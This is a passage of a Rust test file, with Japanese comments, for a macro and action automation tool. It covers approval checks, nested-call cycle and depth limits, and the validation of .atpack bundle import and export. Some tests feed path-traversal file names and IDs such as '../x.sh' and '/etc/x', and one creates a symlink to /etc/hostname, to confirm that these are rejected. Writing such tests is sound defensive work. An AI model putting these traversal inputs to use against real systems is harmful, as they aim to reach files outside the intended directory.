    assert_eq!(code(env.run("parent")), ErrorCode::ApprovalRequired);
    assert!(env.fake.state().calls.is_empty());

    // 呼び先の呼び先、呼び先が呼ぶ未承認のアクションも同じ
    env.put_action("obs", obs_atact(), "true");
    env.create(named(
        "leaf",
        json!([{"type": "custom", "action": "obs", "params": {"scene": "a"}}]),
    ));
    env.create(named("mid", json!([call_of("leaf")])));
    env.create(named("top", json!([{"type": "delay", "ms": 1}, call_of("mid")])));
    assert_eq!(code(env.run("top")), ErrorCode::ApprovalRequired);
    assert!(env.fake.state().calls.is_empty());
}

#[test]
fn call_macro_is_reverified_right_before_the_call() {
    let mut env = Env::new();
    env.create(named("child", json!([{"type": "delay", "ms": 7}])));
    env.create(named(
        "parent",
        json!([{"type": "run_command", "command": "x"}, call_of("child")]),
    ));
    // 実行の途中（run_command の中）で呼び先が書き換えられる
    let path = env.macro_path("child");
    env.fake.state().run = Box::new(move |_| {
        let text = std::fs::read_to_string(&path).unwrap();
        std::fs::write(&path, text.replace("7", "8")).unwrap();
        Ok(CommandOutput {
            code: Some(0),
            stdout: Vec::new(),
        })
    });
    let e = env.run("parent").unwrap_err();
    assert_eq!(e.code, ErrorCode::HashMismatch);
    assert!(
        e.message.contains("2 番目のアクション（call_macro）"),
        "{}",
        e.message
    );
    assert!(!env.fake.state().calls.iter().any(|c| matches!(c, Call::Sleep(_))));
}

#[test]
fn call_macro_depth_and_cycles_are_checked_at_runtime() {
    let mut env = Env::new();
    // 8 本はよくて、9 本目を足すと plan で断る
    env.create(named("m8", json!([{"type": "delay", "ms": 1}])));
    for i in (1..8).rev() {
        env.create(named(&format!("m{i}"), json!([call_of(&format!("m{}", i + 1))])));
    }
    env.run("m1").unwrap();
    let e = env
        .call(
            "macro.plan",
            json!({"op": "create", "macro": named("m0", json!([call_of("m1")]))}),
        )
        .unwrap_err();
    assert!(e.message.contains("深すぎます"), "{}", e.message);
    // ファイルと承認記録が揃っていても、実行時に止める
    force_approved(&env, named("m0", json!([call_of("m1")])));
    env.fake.state().calls.clear();
    assert_eq!(code(env.run("m0")), ErrorCode::InvalidDefinition);
    assert!(env.fake.state().calls.is_empty());

    force_approved(
        &env,
        named("x", json!([{"type": "delay", "ms": 1}, call_of("y")])),
    );
    force_approved(&env, named("y", json!([call_of("x")])));
    let e = env.run("x").unwrap_err();
    assert!(e.message.contains("循環"), "{}", e.message);
    assert!(env.fake.state().calls.is_empty());
}

#[test]
fn bundle_includes_callees_and_rewrites_references() {
    let mut env = Env::new();
    env.put_action("obs", obs_atact(), "true");
    env.create(named(
        "leaf",
        json!([{"type": "custom", "action": "obs", "params": {"scene": "a"}}]),
    ));
    env.create(named("root", json!([call_of("leaf")])));
    let pack = env
        .call("bundle.export", json!({"kind": "macro", "id": "root"}))
        .unwrap()["pack"]
        .clone();
    assert_eq!(pack["macros"][0]["id"], "root");
    assert_eq!(pack["macros"][1]["id"], "leaf");
    assert_eq!(pack["actions"][0]["id"], "obs");
    let info = env.call("bundle.inspect", json!({"pack": pack})).unwrap();
    assert_eq!(info["macros"][0]["calls"], json!(["leaf"]));

    // 別の ID で追加すると、参照も書き換わる。取り込んだものは未承認で、実行できない
    let r = env
        .call(
            "bundle.import",
            json!({"pack": pack, "resolutions": [
                {"kind": "macro", "id": "root", "resolution": "rename"},
                {"kind": "macro", "id": "leaf", "resolution": "rename"},
                {"kind": "action", "id": "obs", "resolution": "rename"}
            ]}),
        )
        .unwrap();
    assert_eq!(r["macros"][1]["new_id"], "leaf-2");
    let root = env.call("macro.get", json!({"id": "root-2"})).unwrap();
    assert_eq!(root["macro"]["actions"][0]["macro"], "leaf-2");
    let leaf = env.call("macro.get", json!({"id": "leaf-2"})).unwrap();
    assert_eq!(leaf["macro"]["actions"][0]["action"], "obs-2");
    assert_eq!(code(env.run("root-2")), ErrorCode::ApprovalRequired);

    // 呼び先が入っていない・循環する pack は何も書かない
    for (macros, want) in [
        (
            json!([named("p", json!([call_of("leaf")]))]),
            ".atpack に入っていません",
        ),
        (
            json!([
                named("p", json!([call_of("q")])),
                named("q", json!([call_of("p")]))
            ]),
            "循環",
        ),
    ] {
        let e = env
            .call("bundle.inspect", json!({"pack": {"format": 1, "macros": macros}}))
            .unwrap_err();
        assert!(e.message.contains(want), "{}", e.message);
    }

    // スキップして既存のマクロを呼ぶことになると循環する場合も、何も書かない
    force_approved(&env, named("old", json!([call_of("new")])));
    let pack = json!({"format": 1, "macros": [
        named("new", json!([call_of("old")])),
        named("old", json!([{"type": "delay", "ms": 1}]))
    ]});
    let e = env.call("bundle.import", json!({"pack": pack})).unwrap_err();
    assert!(e.message.contains("循環"), "{}", e.message);
    assert!(!env.macro_path("new").exists());
}

#[test]
fn app_routes_macro_requests_and_runs_on_executor_thread() {
    let tmp = TempDir::new("macros-app");
    let fake = FakePlatform::default();
    let broadcaster = Broadcaster::default();
    let events = broadcaster.subscribe();
    let svc = MacroService::new(
        tmp.path().to_path_buf(),
        Box::new(fake.clone()),
        broadcaster.clone(),
    );
    let mut app = App::new(Box::new(FakeBackend::default()), broadcaster).with_macros(svc);

    let plan = app
        .handle(Request::from_parts("macro.plan", json!({"op": "create", "macro": simple("m1")})).unwrap())
        .unwrap();
    app.handle(Request::from_parts("macro.apply", json!({"plan_id": plan["plan_id"]})).unwrap())
        .unwrap();

    let (tx, rx) = mpsc::channel();
    app.start_macro_test("m1".into(), Box::new(move |o| tx.send(o).unwrap()));
    let outcome = rx.recv_timeout(Duration::from_secs(5)).unwrap().unwrap();
    assert_eq!(outcome["id"], "m1");
    assert_eq!(fake.state().calls, vec![Call::Sleep(Duration::from_millis(5))]);
    let evs: Vec<Event> = events.try_iter().map(|l| Event::decode(&l).unwrap()).collect();
    assert!(evs.contains(&Event::MacroExecuted(MacroExecuted {
        id: "m1".into(),
        ok: true,
        error_code: None,
        message: None,
    })));

    // マクロが無い App は internal
    let mut bare = App::new(Box::new(FakeBackend::default()), Broadcaster::default());
    assert_eq!(code(bare.handle(Request::MacroList)), ErrorCode::Internal);
}

// ---------------------------------------------------------------------------
// インポート・エクスポート（ipc.md §4.28〜§4.30）
// ---------------------------------------------------------------------------

mod bundle_tests {
    use super::bundle::{MAX_PACK_BYTES, base64_decode, base64_encode};
    use super::*;

    fn custom_macro(id: &str, action: &str) -> Value {
        json!({"id": id, "name": "OBS を呼ぶ", "actions": [
            {"type": "run_command", "command": "echo hi"},
            {"type": "custom", "action": action, "params": {"scene": "a"}}
        ]})
    }

    /// 呼び元のアクション（スクリプト＋バイナリ入りのファイル）とマクロを置いて承認し、書き出す。
    fn exported_macro_pack() -> Value {
        let mut env = Env::new();
        env.put_action("obs", obs_atact(), "echo $ATELIER_ARG_SCENE");
        std::fs::create_dir_all(env.action_dir("obs").join("lib")).unwrap();
        std::fs::write(env.action_dir("obs").join("lib/blob.bin"), [0u8, 255, 1, 254, 2]).unwrap();
        env.approve_action("obs");
        env.create(custom_macro("m1", "obs"));
        env.call("bundle.export", json!({"kind": "macro", "id": "m1"}))
            .unwrap()["pack"]
            .clone()
    }

    fn file(path: &str, bytes: &[u8]) -> Value {
        json!({"path": path, "content_base64": base64_encode(bytes)})
    }

    fn atact_bytes() -> Vec<u8> {
        serde_json::to_vec(&obs_atact()).unwrap()
    }

    fn pack_with_action(files: Vec<Value>) -> Value {
        json!({"format": 1, "actions": [{"id": "obs", "files": files}]})
    }

    fn good_files() -> Vec<Value> {
        vec![
            file("action.atact", &atact_bytes()),
            file("run.sh", b"true"),
            file("run.ps1", b"x"),
        ]
    }

    fn import(env: &mut Env, pack: &Value, resolutions: Value) -> Result<Value, ErrorBody> {
        env.call("bundle.import", json!({"pack": pack, "resolutions": resolutions}))
    }

    fn status_of(env: &mut Env, kind: &str, id: &str) -> String {
        let list = env.call(&format!("{kind}.list"), json!({})).unwrap();
        list[format!("{kind}s")]
            .as_array()
            .unwrap()
            .iter()
            .find(|x| x["id"] == id)
            .map(|x| x["status"].as_str().unwrap().to_string())
            .unwrap_or_else(|| "none".into())
    }

    #[test]
    fn base64_matches_known_vectors_and_round_trips() {
        for (raw, enc) in [
            ("", ""),
            ("f", "Zg=="),
            ("fo", "Zm8="),
            ("foo", "Zm9v"),
            ("foob", "Zm9vYg=="),
            ("fooba", "Zm9vYmE="),
            ("foobar", "Zm9vYmFy"),
        ] {
            assert_eq!(base64_encode(raw.as_bytes()), enc);
            assert_eq!(base64_decode(enc).unwrap(), raw.as_bytes());
        }
        let all: Vec<u8> = (0..=255u8).collect();
        assert_eq!(base64_decode(&base64_encode(&all)).unwrap(), all);
        for bad in ["Zg=", "Z", "Zm9v!", "Zg==Zg==", "=Zg=", "Zm=v", "Z===", " Zg="] {
            assert!(base64_decode(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn export_macro_bundles_called_actions_without_approvals() {
        let pack = exported_macro_pack();
        assert_eq!(pack["format"], 1);
        assert_eq!(pack["macros"].as_array().unwrap().len(), 1);
        assert_eq!(pack["macros"][0]["id"], "m1");
        assert_eq!(pack["actions"].as_array().unwrap().len(), 1);
        assert_eq!(pack["actions"][0]["id"], "obs");
        let paths: Vec<&str> = pack["actions"][0]["files"]
            .as_array()
            .unwrap()
            .iter()
            .map(|f| f["path"].as_str().unwrap())
            .collect();
        assert_eq!(paths, ["action.atact", "lib/blob.bin", "run.sh"]);
        // 承認記録（ハッシュ・承認時刻）は入らない
        let text = pack.to_string();
        assert!(
            !text.contains("approved_at") && !text.contains("sha256"),
            "{text}"
        );
    }

    #[test]
    fn export_action_only_and_errors() {
        let mut env = Env::new();
        env.put_action("obs", obs_atact(), "true");
        let pack = env
            .call("bundle.export", json!({"kind": "action", "id": "obs"}))
            .unwrap()["pack"]
            .clone();
        assert!(pack["macros"].as_array().unwrap().is_empty());
        assert_eq!(pack["actions"][0]["id"], "obs");
        // 未承認でも書き出せる（保存済みのファイルをそのまま）
        assert_eq!(
            code(env.call("bundle.export", json!({"kind": "action", "id": "nope"}))),
            ErrorCode::NotFound
        );
        assert_eq!(
            code(env.call("bundle.export", json!({"kind": "macro", "id": "nope"}))),
            ErrorCode::NotFound
        );
        // 呼び先が壊れている・無いマクロは書き出せない
        env.create(json!({"id": "m", "name": "x", "actions": [{"type": "delay", "ms": 1}]}));
        std::fs::write(
            env.macro_path("g"),
            render_macro_file(&serde_json::from_value(custom_macro("g", "gone")).unwrap()),
        )
        .unwrap();
        assert_eq!(
            code(env.call("bundle.export", json!({"kind": "macro", "id": "g"}))),
            ErrorCode::InvalidDefinition
        );
    }

    #[cfg(unix)]
    #[test]
    fn export_refuses_actions_with_symlinks() {
        let mut env = Env::new();
        env.put_action("obs", obs_atact(), "true");
        std::os::unix::fs::symlink("/etc/hostname", env.action_dir("obs").join("link")).unwrap();
        assert_eq!(
            code(env.call("bundle.export", json!({"kind": "action", "id": "obs"}))),
            ErrorCode::InvalidDefinition
        );
    }

    #[test]
    fn round_trip_imports_everything_unapproved() {
        let pack = exported_macro_pack();
        let mut env = Env::new();
        let info = env.call("bundle.inspect", json!({"pack": pack})).unwrap();
        assert_eq!(info["macros"][0]["id"], "m1");
        assert_eq!(info["macros"][0]["uses"], json!(["obs"]));
        assert_eq!(info["macros"][0]["exists"], false);
        assert_eq!(info["actions"][0]["exists"], false);
        assert_eq!(
            info["actions"][0]["files"][1],
            json!({"path": "lib/blob.bin", "size": 5})
        );
        assert!(!env.macro_path("m1").exists(), "inspect は書かない");
        assert!(env.events().is_empty());

        let r = import(&mut env, &pack, json!([])).unwrap();
        assert_eq!(r["macros"][0], json!({"id": "m1", "outcome": "added"}));
        assert_eq!(r["actions"][0], json!({"id": "obs", "outcome": "added"}));
        // ファイルがそのまま入っている（バイナリも）
        assert_eq!(
            std::fs::read(env.action_dir("obs").join("lib/blob.bin")).unwrap(),
            [0u8, 255, 1, 254, 2]
        );
        assert_eq!(
            std::fs::read_to_string(env.action_dir("obs").join("run.sh")).unwrap(),
            "echo $ATELIER_ARG_SCENE"
        );
        // すべて未承認。承認記録は無い。実行できない
        assert_eq!(status_of(&mut env, "macro", "m1"), "unapproved");
        assert_eq!(status_of(&mut env, "action", "obs"), "unapproved");
        assert_eq!(env.store().load_approvals(), Approvals::default());
        assert!(!env.tmp.path().join("approvals.json").exists());
        assert_eq!(code(env.run("m1")), ErrorCode::ApprovalRequired);
        // 後始末の一時ディレクトリが残らない
        let left: Vec<_> = std::fs::read_dir(env.tmp.path().join("actions"))
            .unwrap()
            .map(|e| e.unwrap().file_name().into_string().unwrap())
            .collect();
        assert_eq!(left, ["obs"]);
        // イベント
        let evs = env.events();
        assert!(evs.iter().any(|e| matches!(e, Event::ActionChanged(a) if a.id == "obs" && a.status == ApprovalStatus::Unapproved)));
        assert!(evs.iter().any(|e| matches!(e, Event::MacroChanged(m) if m.id == "m1" && m.change == MacroChangeKind::Created && m.revision.is_some())));

        // 既存の承認の流れを通れば動く
        env.approve_action("obs");
        let rev = env.call("macro.get", json!({"id": "m1"})).unwrap();
        let def = rev["macro"].clone();
        let plan = env
            .call(
                "macro.plan",
                json!({"op": "update", "macro": def, "base_revision": rev["revision"]}),
            )
            .unwrap();
        env.call("macro.apply", json!({"plan_id": plan["plan_id"]}))
            .unwrap();
        assert!(env.run("m1").is_ok());

        // 取り込み先からもう一度書き出すと、元と同じ中身
        let again = env
            .call("bundle.export", json!({"kind": "macro", "id": "m1"}))
            .unwrap()["pack"]
            .clone();
        assert_eq!(again, pack);
    }

    #[test]
    fn default_resolution_is_skip_for_conflicts_only() {
        let pack = exported_macro_pack();
        let mut env = Env::new();
        env.put_action("obs", obs_atact(), "ORIGINAL");
        env.create(simple("m1"));
        let before = std::fs::read(env.macro_path("m1")).unwrap();
        let r = import(&mut env, &pack, json!([])).unwrap();
        assert_eq!(r["macros"][0]["outcome"], "skipped");
        assert_eq!(r["actions"][0]["outcome"], "skipped");
        assert_eq!(std::fs::read(env.macro_path("m1")).unwrap(), before);
        assert_eq!(
            std::fs::read_to_string(env.action_dir("obs").join("run.sh")).unwrap(),
            "ORIGINAL"
        );
        // 重なると分かる
        let info = env.call("bundle.inspect", json!({"pack": pack})).unwrap();
        assert_eq!(info["macros"][0]["exists"], true);
        assert_eq!(info["actions"][0]["exists"], true);
        // 何も変わっていないので、承認済みのマクロは承認済みのまま
        assert_eq!(status_of(&mut env, "macro", "m1"), "approved");
    }

    #[test]
    fn rename_adds_under_new_ids_and_rewrites_references() {
        let pack = exported_macro_pack();
        let mut env = Env::new();
        env.put_action("obs", obs_atact(), "ORIGINAL");
        env.approve_action("obs");
        env.create(simple("m1"));
        env.create(simple("m1-2")); // 候補が埋まっていたら次の番号
        let r = import(
            &mut env,
            &pack,
            json!([
                {"kind": "macro", "id": "m1", "resolution": "rename"},
                {"kind": "action", "id": "obs", "resolution": "rename"}
            ]),
        )
        .unwrap();
        assert_eq!(
            r["actions"][0],
            json!({"id": "obs", "outcome": "renamed", "new_id": "obs-2"})
        );
        assert_eq!(
            r["macros"][0],
            json!({"id": "m1", "outcome": "renamed", "new_id": "m1-3"})
        );
        // 同梱マクロの custom.action が新しい ID を指す。id も新しい
        let got = env.call("macro.get", json!({"id": "m1-3"})).unwrap();
        assert_eq!(got["macro"]["id"], "m1-3");
        assert_eq!(got["macro"]["actions"][1]["action"], "obs-2");
        assert_eq!(got["status"], "unapproved");
        // 既存のものは触らない
        assert_eq!(
            std::fs::read_to_string(env.action_dir("obs").join("run.sh")).unwrap(),
            "ORIGINAL"
        );
        assert_eq!(status_of(&mut env, "action", "obs"), "approved");
        assert_eq!(status_of(&mut env, "action", "obs-2"), "unapproved");
        // 新しいマクロは plan に通る（参照が正しい）
        let def = got["macro"].clone();
        let plan = env
            .call(
                "macro.plan",
                json!({"op": "update", "macro": def, "base_revision": got["revision"]}),
            )
            .unwrap();
        assert_eq!(plan["actions"][0]["id"], "obs-2");
        let evs = env.events();
        assert!(
            evs.iter()
                .any(|e| matches!(e, Event::MacroChanged(m) if m.id == "m1-3"))
        );
    }

    #[test]
    fn rename_only_macro_keeps_action_reference_when_action_has_no_conflict() {
        let pack = exported_macro_pack();
        let mut env = Env::new();
        env.create(simple("m1"));
        let r = import(
            &mut env,
            &pack,
            json!([{"kind": "macro", "id": "m1", "resolution": "rename"}]),
        )
        .unwrap();
        assert_eq!(r["actions"][0]["outcome"], "added");
        let got = env.call("macro.get", json!({"id": "m1-2"})).unwrap();
        assert_eq!(got["macro"]["actions"][1]["action"], "obs");
    }

    #[test]
    fn overwrite_replaces_files_and_drops_approvals() {
        let pack = exported_macro_pack();
        let mut env = Env::new();
        env.put_action("obs", obs_atact(), "ORIGINAL");
        std::fs::write(env.action_dir("obs").join("stale.txt"), "古い").unwrap();
        env.approve_action("obs");
        env.create(simple("m1"));
        assert_eq!(status_of(&mut env, "macro", "m1"), "approved");
        let r = import(
            &mut env,
            &pack,
            json!([
                {"kind": "macro", "id": "m1", "resolution": "overwrite"},
                {"kind": "action", "id": "obs", "resolution": "overwrite"}
            ]),
        )
        .unwrap();
        assert_eq!(r["macros"][0]["outcome"], "overwritten");
        assert_eq!(r["actions"][0]["outcome"], "overwritten");
        // ディレクトリごと入れ替わる（古いファイルは残らない）
        assert!(!env.action_dir("obs").join("stale.txt").exists());
        assert!(env.action_dir("obs").join("lib/blob.bin").exists());
        // 承認記録は消え、未承認になる（上書きしたものは実行されない）
        let approvals = env.store().load_approvals();
        assert!(approvals.macros.is_empty() && approvals.actions.is_empty());
        assert_eq!(status_of(&mut env, "macro", "m1"), "unapproved");
        assert_eq!(status_of(&mut env, "action", "obs"), "unapproved");
        assert_eq!(code(env.run("m1")), ErrorCode::ApprovalRequired);
        let evs = env.events();
        assert!(evs.iter().any(
            |e| matches!(e, Event::MacroChanged(m) if m.id == "m1" && m.change == MacroChangeKind::Updated)
        ));
    }

    #[test]
    fn stale_approval_records_do_not_make_imports_approved() {
        // ファイルだけ消されて承認記録が残っている ID に取り込んでも、承認済みにならない
        let pack = exported_macro_pack();
        let mut env = Env::new();
        import(&mut env, &pack, json!([])).unwrap();
        // 取り込んだ中身と一致する承認記録を仕込んでから、ファイルだけ消す
        let mut a = Approvals::default();
        let rev = sha256_hex(&std::fs::read(env.macro_path("m1")).unwrap());
        a.macros.insert(
            "m1".into(),
            MacroApproval {
                sha256: rev,
                approved_at: 1,
            },
        );
        let scan = env.store().scan_action("obs").unwrap().unwrap();
        a.actions.insert(
            "obs".into(),
            ActionApproval {
                sha256: scan.hash,
                files: Default::default(),
                approved_at: 1,
            },
        );
        env.store().save_approvals(&a).unwrap();
        std::fs::remove_file(env.macro_path("m1")).unwrap();
        std::fs::remove_dir_all(env.action_dir("obs")).unwrap();
        import(&mut env, &pack, json!([])).unwrap();
        assert_eq!(env.store().load_approvals(), Approvals::default());
    }

    #[test]
    fn skipped_action_must_still_fit_the_imported_macro() {
        let pack = exported_macro_pack();
        let mut env = Env::new();
        // 既にある obs は引数 scene を持たない → 取り込むマクロの params が合わない
        env.put_action(
            "obs",
            json!({"format": 1, "name": "別物", "run": {"linux": "run.sh"}}),
            "true",
        );
        let e = import(&mut env, &pack, json!([])).unwrap_err();
        assert_eq!(e.code, ErrorCode::InvalidParams);
        assert!(e.message.contains("別の ID"), "{}", e.message);
        assert!(!env.macro_path("m1").exists(), "何も書かない");
        // 別 ID で追加すれば通る
        import(
            &mut env,
            &pack,
            json!([{"kind": "action", "id": "obs", "resolution": "rename"}]),
        )
        .unwrap();
        assert!(env.macro_path("m1").exists());
    }

    #[test]
    fn invalid_packs_are_rejected_without_writing() {
        let mut env = Env::new();
        let mut cases: Vec<(&str, Value, &str)> = Vec::new();
        cases.push(("not object", json!([]), "pack"));
        cases.push(("no format", json!({"macros": []}), "format"));
        cases.push((
            "unknown format",
            json!({"format": 2, "macros": []}),
            "知らない形式",
        ));
        cases.push(("empty", json!({"format": 1}), "入っていません"));
        cases.push((
            "dotdot",
            pack_with_action(vec![
                file("action.atact", &atact_bytes()),
                file("run.sh", b""),
                file("../x.sh", b""),
            ]),
            "相対パス",
        ));
        cases.push((
            "absolute",
            pack_with_action(vec![file("action.atact", &atact_bytes()), file("/etc/x", b"")]),
            "相対パス",
        ));
        cases.push((
            "backslash",
            pack_with_action(vec![file("action.atact", &atact_bytes()), file("a\\b", b"")]),
            "相対パス",
        ));
        cases.push((
            "dup path",
            pack_with_action(vec![
                file("action.atact", &atact_bytes()),
                file("run.sh", b""),
                file("run.sh", b""),
            ]),
            "同じパス",
        ));
        cases.push((
            "file vs dir",
            pack_with_action(vec![
                file("action.atact", &atact_bytes()),
                file("run.sh", b""),
                file("a", b""),
                file("a/b", b""),
            ]),
            "重なっています",
        ));
        cases.push((
            "bad base64",
            pack_with_action(vec![json!({"path": "action.atact", "content_base64": "###"})]),
            "content_base64",
        ));
        cases.push((
            "no atact",
            pack_with_action(vec![file("run.sh", b"")]),
            "action.atact がありません",
        ));
        cases.push((
            "bad atact json",
            pack_with_action(vec![file("action.atact", b"{broken")]),
            "JSON として読めません",
        ));
        cases.push((
            "bad atact schema",
            pack_with_action(vec![file(
                "action.atact",
                br#"{"format":1,"name":"x","run":{"linux":"../x"}}"#,
            )]),
            "run.linux",
        ));
        cases.push((
            "bad action id",
            json!({"format": 1, "actions": [{"id": "../x", "files": []}]}),
            "使えない ID",
        ));
        cases.push((
            "too many files",
            pack_with_action(
                std::iter::once(file("action.atact", &atact_bytes()))
                    .chain((0..256).map(|i| file(&format!("f{i}"), b"")))
                    .collect(),
            ),
            "files",
        ));
        cases.push((
            "macro bad key",
            json!({"format": 1, "macros": [{"id": "m", "name": "x", "actions": [{"type": "send_keys", "keys": ["HYPER"]}]}]}),
            "macros[0]",
        ));
        cases.push((
            "macro bad id",
            json!({"format": 1, "macros": [{"id": "../m", "name": "x", "actions": [{"type": "delay", "ms": 1}]}]}),
            "macros[0]",
        ));
        cases.push((
            "macro dup",
            json!({"format": 1, "macros": [simple("m"), simple("m")]}),
            "同じ ID",
        ));
        cases.push((
            "macro calls action not in pack",
            json!({"format": 1, "macros": [custom_macro("m", "obs")]}),
            "入っていません",
        ));
        let mut wrong_params = pack_with_action(good_files());
        wrong_params["macros"] =
            json!([{"id": "m", "name": "x", "actions": [{"type": "custom", "action": "obs"}]}]);
        cases.push(("macro params mismatch", wrong_params, "必須"));
        for (name, pack, needle) in cases {
            let e = env
                .call("bundle.inspect", json!({"pack": pack.clone()}))
                .unwrap_err();
            assert_eq!(e.code, ErrorCode::InvalidParams, "{name}: {}", e.message);
            assert!(e.message.contains(needle), "{name}: {}", e.message);
            let e = import(&mut env, &pack, json!([])).unwrap_err();
            assert_eq!(e.code, ErrorCode::InvalidParams, "{name}");
        }
        assert!(!env.tmp.path().join("macros").exists());
        assert!(!env.tmp.path().join("actions").exists());
        assert!(!env.tmp.path().join("approvals.json").exists());
        // resolutions が .atpack に無い項目を指す
        let e = import(
            &mut env,
            &pack_with_action(good_files()),
            json!([{"kind": "macro", "id": "zzz", "resolution": "skip"}]),
        )
        .unwrap_err();
        assert_eq!(e.code, ErrorCode::InvalidParams);
    }

    #[test]
    fn size_limits() {
        let mut env = Env::new();
        // アクション1個の合計 16 MiB を超える
        let big = vec![b'a'; 9 * 1024 * 1024];
        let pack = pack_with_action(vec![
            file("action.atact", &atact_bytes()),
            file("a", &big),
            file("b", &big),
        ]);
        let e = env.call("bundle.inspect", json!({"pack": pack})).unwrap_err();
        assert!(e.message.contains("16 MiB"), "{}", e.message);
        // .atpack 全体の上限
        let huge = "A".repeat(MAX_PACK_BYTES + 1);
        let pack = json!({"format": 1, "actions": [{"id": "obs", "files": [{"path": "action.atact", "content_base64": huge}]}]});
        let e = env.call("bundle.inspect", json!({"pack": pack})).unwrap_err();
        assert!(e.message.contains("大きすぎます"), "{}", e.message);
        // 16 MiB ちょうどは通る
        let ok = vec![b'a'; 16 * 1024 * 1024 - atact_bytes().len()];
        let pack = pack_with_action(vec![
            file("action.atact", &atact_bytes()),
            file("run.sh", &ok),
            file("run.ps1", b""),
        ]);
        env.call("bundle.inspect", json!({"pack": pack})).unwrap();
    }

    #[test]
    fn failure_while_writing_rolls_back() {
        let pack = exported_macro_pack();
        let mut env = Env::new();
        // macros が通常のファイルだとマクロを書けない（アクションを置いた後で失敗する）
        std::fs::write(env.tmp.path().join("macros"), b"not a dir").unwrap();
        let e = import(&mut env, &pack, json!([])).unwrap_err();
        assert_eq!(e.code, ErrorCode::Internal);
        assert!(!env.action_dir("obs").exists(), "置いたアクションを戻す");
        let left: Vec<_> = std::fs::read_dir(env.tmp.path().join("actions"))
            .map(|rd| rd.map(|e| e.unwrap().file_name()).collect())
            .unwrap_or_default();
        assert!(left.is_empty(), "{left:?}");
        assert!(env.events().is_empty(), "失敗したらイベントを送らない");

        // 上書きの失敗では元のアクションが戻る
        let mut env = Env::new();
        env.put_action("obs", obs_atact(), "ORIGINAL");
        env.approve_action("obs");
        std::fs::write(env.tmp.path().join("macros"), b"not a dir").unwrap();
        let _ = env.events();
        let e = import(
            &mut env,
            &pack,
            json!([{"kind": "action", "id": "obs", "resolution": "overwrite"}]),
        )
        .unwrap_err();
        assert_eq!(e.code, ErrorCode::Internal);
        assert_eq!(
            std::fs::read_to_string(env.action_dir("obs").join("run.sh")).unwrap(),
            "ORIGINAL"
        );
        assert_eq!(status_of(&mut env, "action", "obs"), "approved", "承認記録も残る");
        assert!(env.events().is_empty());
    }

    #[test]
    fn requests_decode_and_cli_cannot_import() {
        let r = Request::from_parts("bundle.export", json!({"kind": "macro", "id": "m"})).unwrap();
        assert_eq!(r.method(), "bundle.export");
        assert!(Request::from_parts("bundle.export", json!({"kind": "profile", "id": "m"})).is_err());
        assert!(Request::from_parts("bundle.import", json!({})).is_err());
        let r = Request::from_parts("bundle.import", json!({"pack": {}})).unwrap();
        let Request::BundleImport(p) = r else { panic!() };
        assert!(p.resolutions.is_empty());
    }
}

// ---------------------------------------------------------------------------
// ひな形づくり（ipc.md §4.31）
// ---------------------------------------------------------------------------

mod scaffold_tests {
    use super::*;
    use crate::macros::store::{ActionApproval, Approvals};

    fn create(env: &mut Env, id: &str, name: &str, description: Option<&str>) -> Result<Value, ErrorBody> {
        let mut p = json!({"id": id, "name": name});
        if let Some(d) = description {
            p["description"] = json!(d);
        }
        env.call("action.create", p)
    }

    #[test]
    fn creates_a_valid_unapproved_template_and_broadcasts() {
        let mut env = Env::new();
        let r = create(&mut env, "hello", "あいさつ", Some("通知を出す")).unwrap();
        assert_eq!(r["id"], "hello");
        assert_eq!(r["status"], "unapproved");
        assert_eq!(r["dir"], env.action_dir("hello").display().to_string());

        // ActionFile として valid で、入力した名前・説明・例の引数・run が入っている
        let text = std::fs::read_to_string(env.action_dir("hello").join("action.atact")).unwrap();
        let def = atelier_core::macros::parse_action_file(&serde_json::from_str(&text).unwrap()).unwrap();
        assert_eq!(def.name, "あいさつ");
        assert_eq!(def.description.as_deref(), Some("通知を出す"));
        assert_eq!(def.params.len(), 1);
        assert_eq!(def.params[0].name, "message");
        assert!(def.params[0].required);
        assert_eq!(def.run.linux.as_deref(), Some("run.sh"));
        let script = std::fs::read_to_string(env.action_dir("hello").join("run.sh")).unwrap();
        assert!(script.contains("ATELIER_ARG_MESSAGE"));
        assert!(script.contains("notify-send"));

        // action.get で未承認として読め、dir も返る。実行は approval_required
        let got = env.call("action.get", json!({"id": "hello"})).unwrap();
        assert_eq!(got["action"]["status"], "unapproved");
        assert_eq!(got["action"]["dir"], r["dir"]);
        assert!(env.store().load_approvals().actions.is_empty());

        // イベント
        let evs = env.events();
        assert_eq!(evs.len(), 1);
        let Event::ActionChanged(c) = &evs[0] else {
            panic!("{evs:?}")
        };
        assert_eq!((c.id.as_str(), c.status), ("hello", ApprovalStatus::Unapproved));
    }

    #[test]
    fn template_can_be_approved_and_run_from_a_macro() {
        let mut env = Env::new();
        create(&mut env, "hello", "あいさつ", None).unwrap();
        env.approve_action("hello");
        let got = env.call("action.get", json!({"id": "hello"})).unwrap();
        assert_eq!(got["action"]["status"], "approved");
        // 説明が無ければ description は書かない
        let text = std::fs::read_to_string(env.action_dir("hello").join("action.atact")).unwrap();
        assert!(!text.contains("description\": \"\""));
        assert!(
            !serde_json::from_str::<Value>(&text)
                .unwrap()
                .get("description")
                .is_some()
        );
        // 例の引数を渡すマクロが plan を通る（引数の定義に合う）
        env.create(json!({
            "id": "m", "name": "m",
            "actions": [{"type": "custom", "action": "hello", "params": {"message": "やあ"}}]
        }));
    }

    #[test]
    fn stale_approval_is_removed() {
        let mut env = Env::new();
        let mut a = Approvals::default();
        a.actions.insert(
            "hello".into(),
            ActionApproval {
                sha256: "0".repeat(64),
                files: Default::default(),
                approved_at: 1,
            },
        );
        env.store().save_approvals(&a).unwrap();
        create(&mut env, "hello", "あいさつ", None).unwrap();
        assert!(env.store().load_approvals().actions.is_empty());
        let got = env.call("action.get", json!({"id": "hello"})).unwrap();
        assert_eq!(got["action"]["status"], "unapproved");
    }

    #[test]
    fn existing_directory_is_conflict_and_nothing_is_written() {
        let mut env = Env::new();
        env.put_action("obs", obs_atact(), "echo hi\n");
        let before = std::fs::read(env.action_dir("obs").join("action.atact")).unwrap();
        env.events();
        assert_eq!(code(create(&mut env, "obs", "x", None)), ErrorCode::Conflict);
        assert_eq!(
            std::fs::read(env.action_dir("obs").join("action.atact")).unwrap(),
            before
        );
        assert_eq!(
            std::fs::read_to_string(env.action_dir("obs").join("run.sh")).unwrap(),
            "echo hi\n"
        );
        assert!(env.events().is_empty());
        // 空のディレクトリ・リンクでも conflict
        std::fs::create_dir_all(env.action_dir("empty")).unwrap();
        assert_eq!(code(create(&mut env, "empty", "x", None)), ErrorCode::Conflict);
        assert!(
            std::fs::read_dir(env.action_dir("empty"))
                .unwrap()
                .next()
                .is_none()
        );
